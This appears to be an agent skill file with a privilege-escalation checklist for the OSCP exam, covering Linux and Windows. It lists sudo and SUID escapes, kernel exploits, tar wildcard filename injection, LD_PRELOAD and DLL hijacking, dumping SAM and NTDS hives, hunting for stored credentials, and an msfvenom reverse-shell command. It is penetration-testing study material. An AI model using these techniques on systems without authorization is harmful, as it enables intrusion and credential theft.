---
name: oscp-privilege-escalation
description: Run this on every unprivileged shell, Linux or Windows, right after you land it. A disciplined enumeration-first checklist for turning a low-priv foothold into root/SYSTEM using only exam-legal manual techniques and allowed helpers.
---

# Privilege Escalation

Enumerate before you exploit. Automate with the allowed enumerators, then READ their output yourself — do not trust a green highlight blindly. Banned on the exam: sqlmap, mass/automated scanners, Responder and spoofing, msfconsole. Metasploit is one-target-only, so prefer manual privesc everywhere.

## Linux

Checklist (run top to bottom):
- `id` / `groups` — note `lxd`/`docker` (container escape to host root), `disk` (debugfs read of any file).
- `sudo -l` — any `NOPASSWD` or allowed binary → check GTFOBins for the escape (e.g. `sudo less`→`!/bin/sh`, `sudo vim -c ':!sh'`).
- SUID: `find / -perm -4000 -type f 2>/dev/null` — match each against GTFOBins.
- Capabilities: `getcap -r / 2>/dev/null` — `cap_setuid+ep` on python/perl → instant root.
- Cron + writable targets: `cat /etc/crontab`, `ls -la /etc/cron.*`; any script/path a root job touches that you can write.
- Kernel: `uname -a` — map to PwnKit (CVE-2021-4034, pkexec), DirtyPipe (5.8–5.16.11), or Sudo Baron Samedit.
- Writable `/etc/passwd`: if writable, add a root user with a known hash.

Less-obvious wins:
- `pspy` (no root needed) — catches hidden/short-lived root cron jobs and the full command lines you can't see in crontab.
- PATH hijack: a root script calls a binary by relative name (e.g. `service` not `/usr/sbin/service`) → drop a malicious binary earlier in PATH.
- Tar wildcard injection: a root cron runs `tar * ` in a writable dir → plant `--checkpoint=1` and `--checkpoint-action=exec=sh payload.sh` as filenames.
- `LD_PRELOAD` / `LD_LIBRARY_PATH`: if `sudo -l` shows `env_keep+=LD_PRELOAD`, compile a shared object with a root-spawning constructor and preload it.
- Internal services: `ss -tlnp` — ports bound to 127.0.0.1 only need a port-forward out to reach (see the pivoting skill).
- `linpeas.sh` to sweep, then read every 95%/red line yourself.

## Windows

Checklist:
- `whoami /priv` — `SeImpersonatePrivilege`/`SeAssignPrimaryToken` → PrintSpoofer or GodPotato for SYSTEM. `SeBackupPrivilege` → read `SAM`+`SYSTEM` hives (or `NTDS.dit` on a DC) offline.
- `whoami /groups` — `Backup Operators`, `DnsAdmins` (malicious DLL via `dnscmd`), `Server Operators` (reconfigure a service).
- Weak service perms: `accesschk.exe -uwcqv <user> *` or PowerUp `Get-ServiceUnquoted`/`Get-ModifiableServiceFile` → rewrite the service `binPath`, then `sc start`.
- Unquoted service path with a writable intermediate dir → drop your exe at the space in the path.
- DLL hijacking: a service/app loads a DLL from a writable directory on its search path → plant yours.
- Writable scheduled tasks: `schtasks /query /fo LIST /v` → replace the action's program if its file/dir is writable.
- AlwaysInstallElevated: both `HKLM` and `HKCU` set → install an msfvenom `.msi` as SYSTEM.
- Stored creds hunt: `cmdkey /list` (+ `runas /savecred`), PowerShell `ConsoleHost_history.txt` and transcript logs, KeePass `.kdbx`, `unattend.xml`/`sysprep.xml`, `web.config`.
- `winPEAS.exe` / PowerUp `Invoke-AllChecks` to sweep, then read it yourself.

Payloads: build with `msfvenom` (allowed), e.g. `msfvenom -p windows/x64/shell_reverse_tcp LHOST=.. LPORT=.. -f exe -o rev.exe`.

Sources: adapted from the operator's Hanes methodology and public references (santosomar/ethical-hacking-agent-skills Apache-2.0, zebbern/secops-cli-guides); techniques only, no code copied.
